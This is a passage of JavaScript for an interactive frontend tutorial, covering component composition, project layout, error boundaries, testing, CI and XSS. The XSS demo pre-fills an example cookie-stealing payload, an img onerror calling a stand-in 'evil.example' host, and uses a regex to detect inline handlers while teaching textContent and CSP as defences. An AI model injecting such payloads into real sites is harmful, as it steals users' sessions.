        compose: "function App() {\n  return (\n    <Layout sidebar={<Sidebar menu={<Menu avatar={<Avatar user={user} />} />} />} />\n  );\n}\n// Only App and Avatar know about user",
        context: "const UserContext = createContext(null);\n<UserContext.Provider value={user}>\n  <Layout />\n</UserContext.Provider>\n// deep inside: const user = useContext(UserContext);"
      }[mode];
    };
    el.append(h("div", { class: "controls" }, seg([["drill", "Prop drilling"], ["compose", "Composition"], ["context", "Context"]], mode, (m) => { mode = m; render(); })), tree, cd);
    render();
  };

  /* ---------- Project structure ---------- */
  D.folders = (el) => {
    const T = {
      type: ["src/", "  components/", "    CartItem.tsx", "    FavouriteButton.tsx", "    ProductCard.tsx", "  hooks/", "    useCart.ts", "    useFavourites.ts", "  services/", "    cartApi.ts", "    favouritesApi.ts", "  pages/", "    CartPage.tsx", "    FavouritesPage.tsx", "  tests/", "    cart.test.ts", "    favourites.test.ts"],
      feature: ["src/", "  features/", "    cart/", "      CartItem.tsx", "      useCart.ts", "      cartApi.ts", "      cart.test.ts", "      index.ts", "    favourites/", "      FavouriteButton.tsx", "      useFavourites.ts", "      favouritesApi.ts", "      favourites.test.ts", "      index.ts", "  shared/ui/", "    Button.tsx", "    Card.tsx"]
    };
    let mode = "type", task = "favourites";
    const pre = h("pre", { class: "codeout", style: "line-height:1.7" });
    const stat = h("div", { class: "caption" });
    const render = () => {
      pre.innerHTML = "";
      let folders = new Set(), files = 0, curFolder = "";
      T[mode].forEach((line) => {
        const isFolder = line.trim().endsWith("/");
        if (isFolder) curFolder = line.trim();
        const hit = !isFolder && line.toLowerCase().includes(task === "favourites" ? "favourite" : "cart");
        if (hit) { files++; folders.add(curFolder); }
        const span = document.createElement("span"); span.textContent = line + "\n";
        if (hit) span.style.cssText = "background:color-mix(in srgb, var(--c-sun) 45%, transparent);color:#FFFFFF;font-weight:700";
        pre.append(span);
      });
      stat.innerHTML = `<b>${files} files in ${folders.size} folder${folders.size === 1 ? "" : "s"}</b> touched to change ${task === "favourites" ? "favourites" : "cart pricing"}. ${mode === "feature" ? "Everything for the feature is in one place." : "The feature is scattered across the codebase."}`;
    };
    el.append(h("div", { class: "controls" }, seg([["type", "Grouped by type"], ["feature", "Grouped by feature"]], mode, (m) => { mode = m; render(); }), seg([["favourites", "Change: favourites"], ["cart", "Change: cart pricing"]], task, (t) => { task = t; render(); })), pre, stat);
    render();
  };

  /* ---------- API layer & error boundaries ---------- */
  D.errorbound = (el) => {
    let fail = true, boundary = false, timers = [];
    const pageEl = h("div", { style: card + ";display:grid;gap:10px;min-height:200px" });
    const clear = () => { timers.forEach(clearTimeout); timers = []; };
    const widget = (title, body) => h("div", { style: "border:2px solid var(--border);border-radius:12px;padding:10px 12px;background:var(--card-2)" }, h("b", null, title), h("div", { style: "font-size:.88rem;margin-top:4px" }, body));
    const render = () => {
      clear(); pageEl.innerHTML = "";
      pageEl.append(widget("🪴 PlantPal", "Header"), widget("Monstera", h("span", { class: "muted" }, "⏳ Loading…")), widget("Recommended for you", h("span", { class: "muted" }, "⏳ Loading…")));
      timers.push(setTimeout(() => {
        if (fail && !boundary) { pageEl.innerHTML = '<div style="display:grid;place-items:center;min-height:180px;text-align:center;color:var(--ink-2)"><b style="font-size:1.1rem">White screen</b><span style="font-size:.88rem">An error in one widget crashed the whole React tree.</span></div>'; return; }
        pageEl.innerHTML = "";
        pageEl.append(widget("🪴 PlantPal", "Header"), widget("Monstera", "Large pot · $34 · ships in 2 days"));
        if (fail) {
          const retry = btn("Try again", () => { const box = pageEl.lastChild; box.lastChild.textContent = "⏳ Retrying…"; timers.push(setTimeout(() => { box.lastChild.textContent = "Fern · Cactus · Calathea"; }, reduce() ? 50 : 700)); });
          pageEl.append(h("div", { style: "border:2px dashed var(--bad);border-radius:12px;padding:10px 12px;background:color-mix(in srgb, var(--bad) 8%, var(--card))" }, h("b", null, "Recommended for you"), h("div", { style: "display:flex;gap:8px;align-items:center;font-size:.88rem;margin-top:4px;flex-wrap:wrap" }, "Couldn't load recommendations.", retry)));
        } else pageEl.append(widget("Recommended for you", "Fern · Cactus · Calathea"));
      }, reduce() ? 50 : 900));
    };
    el.append(h("div", { class: "controls" }, chk("ebFail", "Recommendations API fails", (v) => { fail = v; render(); }, true), chk("ebB", "Wrap it in an error boundary", (v) => { boundary = v; render(); }), btn("Reload", render, true)), pageEl,
      code('// api/products.ts — the only place that knows URLs\nexport async function getRecommendations(): Promise<Product[]> {\n  const res = await fetch(`${API}/recommendations`);\n  if (!res.ok) throw new ApiError(res.status);\n  return res.json();\n}\n\n<ErrorBoundary fallback={<RecsError onRetry={retry} />}>\n  <Recommendations />\n</ErrorBoundary>'));
    render();
    return clear;
  };

  /* ---------- Testing strategy ---------- */
  D.testmix = (el) => {
    const s = { stat: 60, unit: 30, int: 50, e2e: 10 };
    const viz = h("div", { style: "display:grid;gap:6px;justify-items:center" });
    const stats = h("div", { class: "statgrid" });
    const render = () => {
      const lay = [["E2E", s.e2e, "var(--c-coral)"], ["Integration", s.int, "var(--c-sun)"], ["Unit", s.unit, "var(--c-sky)"], ["Static", s.stat, "var(--c-leaf)"]];
      viz.innerHTML = ""; lay.forEach(([n, v, c]) => viz.append(h("div", { style: `width:${30 + v * 0.7}%;max-width:100%;padding:8px 10px;border:2px solid var(--border);border-radius:12px;background:${c};text-align:center;font-weight:800;color:var(--on-accent);transition:width .3s` }, `${n} · ${v}`)));
      const conf = 100 * (1 - Math.exp(-(0.25 * s.stat + 0.35 * s.unit + 1.0 * s.int + 0.9 * s.e2e) / 70));
      const mins = s.unit * 0.02 + s.int * 0.08 + s.e2e * 0.7, flaky = Math.min(60, s.e2e * 0.9);
      stats.innerHTML = `<div class="stat"><b>${Math.round(conf)}%</b><span>confidence (illustrative)</span></div><div class="stat"><b>${mins.toFixed(1)} min</b><span>suite run time</span></div><div class="stat"><b>${flaky.toFixed(0)}%</b><span>chance of a flaky run</span></div>`;
    };
    el.append(h("div", { class: "controls" }, slider("static", 0, 100, s.stat, 5, (v) => { s.stat = v; render(); }), slider("unit tests", 0, 100, s.unit, 5, (v) => { s.unit = v; render(); }), slider("integration tests", 0, 100, s.int, 5, (v) => { s.int = v; render(); }), slider("E2E tests", 0, 100, s.e2e, 5, (v) => { s.e2e = v; render(); })),
      h("div", { class: "row2", style: "align-items:center" }, viz, stats),
      code('// integration test: behaviour, not internals\ntest("adding a plant shows it in the list", async () => {\n  render(<PlantsPage />);\n  await user.type(screen.getByLabelText("Plant name"), "Fern");\n  await user.click(screen.getByRole("button", { name: "Add" }));\n  expect(await screen.findByText("Fern")).toBeInTheDocument();\n});'));
    render();
  };

  /* ---------- CI pipeline ---------- */
  D.pipeline = (el) => {
    const stages = ["Install", "Lint", "Type-check", "Test", "Build", "Deploy preview"];
    let inject = "none", timers = [];
    const fails = { lint: [1, "ESLint: 'user' is assigned a value but never used"], types: [2, "TS2322: Type 'string' is not assignable to type 'number'"], test: [3, "✕ adding a plant shows it in the list (expected \"Fern\")"], build: [4, "Module not found: Can't resolve './Chart'"] };
    const row = h("div", { style: "display:flex;flex-wrap:wrap;gap:6px;align-items:center" });
    const result = h("div", { class: "caption" });
    const run = () => {
      timers.forEach(clearTimeout); timers = [];
      const f = fails[inject];
      row.innerHTML = ""; const els = stages.map((s, i) => { const e = h("span", { style: "padding:8px 12px;border-radius:12px;border:2px solid var(--border);background:var(--card);font-weight:700;font-size:.85rem" }, "○ " + s); row.append(e); if (i < stages.length - 1) row.append(h("span", { "aria-hidden": "true" }, "→")); return e; });
      result.textContent = "Running checks on your pull request…";
      stages.forEach((s, i) => timers.push(setTimeout(() => {
        if (f && i > f[0]) return;
        if (f && i === f[0]) { els[i].textContent = "✕ " + s; els[i].style.background = "color-mix(in srgb, var(--bad) 25%, var(--card))"; result.innerHTML = `<b style="color:var(--bad)">✕ Merge blocked.</b> ${esc(f[1])}`; return; }
        els[i].textContent = "✓ " + s; els[i].style.background = "color-mix(in srgb, var(--good) 25%, var(--card))";
        if (i === stages.length - 1) result.innerHTML = '<b style="color:var(--good)">✓ All checks passed. Ready to merge.</b> Preview: https://pr-42.plantpal.example';
      }, (reduce() ? 30 : 550) * (i + 1))));
    };
    el.append(h("div", { class: "controls" }, seg([["none", "Clean change"], ["lint", "Lint error"], ["types", "Type error"], ["test", "Failing test"], ["build", "Build error"]], inject, (v) => { inject = v; run(); }), btn("▶ Run CI", run, true)), row, result,
      code("# .github/workflows/ci.yml\non: pull_request\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm ci\n      - run: npm run lint\n      - run: npm run typecheck\n      - run: npm test\n      - run: npm run build"));
    run();
    return () => timers.forEach(clearTimeout);
  };

  /* ---------- XSS + monitoring ---------- */
  D.xss = (el) => {
    let mode = "unsafe", csp = false;
    const ta = h("textarea", { id: "xssIn", rows: "2", style: "width:100%;font:.88rem var(--f-mono);padding:8px;border:2px solid var(--border);border-radius:10px;background:var(--card);color:var(--ink)" });
    ta.value = 'Lovely fern! <img src=x onerror="sendCookiesTo(\'evil.example\')">';
    const out = h("div", { style: card + ";min-height:70px" });
    const render = () => {
      const v = ta.value, danger = /<script|on\w+\s*=|javascript:/i.test(v);
      out.innerHTML = "";
      if (mode === "safe") { out.append(h("span", { class: "eyebrow" }, "Rendered with textContent"), h("p", { style: "font-family:var(--f-mono);font-size:.88rem;word-break:break-word" }, v), h("b", { style: "color:var(--good)" }, "✓ Shown as plain text. Nothing runs.")); return; }
      const visible = v.replace(/<[^>]*>/g, "").trim();
      out.append(h("span", { class: "eyebrow" }, "Rendered with innerHTML (simulated)"), h("p", null, visible, /<img/i.test(v) ? " 🖼️✕" : ""));
      if (!danger) out.append(h("b", { style: "color:var(--good)" }, "No script in this comment, but innerHTML is still risky."));
      else if (csp) out.append(h("b", { style: "color:var(--warn)" }, "🛡 CSP blocked the inline event handler. The attack failed, but the real fix is not to use innerHTML."));
      else out.append(h("b", { style: "color:var(--bad)" }, "⚠ The onerror code would run in every visitor's browser and could steal their session. That's XSS."));
    };
    ta.oninput = render;
    const feed = [["TypeError: Cannot read properties of undefined (reading 'price')", "ProductCard.tsx:42", "Chrome 131 · Android", "214 users"], ["ChunkLoadError: Loading chunk reports failed", "app.js", "Safari 18 · iOS", "37 users"], ["LCP 4.8s on /products (p75)", "Web Vitals", "4G phones", "p75"]];
    el.append(h("label", { class: "eyebrow", for: "xssIn" }, "A comment from a user"), ta, h("div", { class: "controls", style: "margin-top:10px" }, seg([["unsafe", "innerHTML (unsafe)"], ["safe", "textContent (safe)"]], mode, (m) => { mode = m; render(); }), chk("xssCsp", "Content Security Policy on", (v) => { csp = v; render(); })), out,
      h("p", { class: "eyebrow", style: "margin-top:16px" }, "Error monitoring (example feed)"),
      h("div", { style: "display:grid;gap:6px" }, ...feed.map(([e, w, b, u]) => h("div", { style: card + ";padding:10px 12px;display:grid;gap:2px" }, h("b", { style: "font-family:var(--f-mono);font-size:.82rem;word-break:break-word" }, e), h("span", { class: "muted", style: "font-size:.8rem" }, `${w} · ${b} · ${u}`)))));
    render();
  };
})();
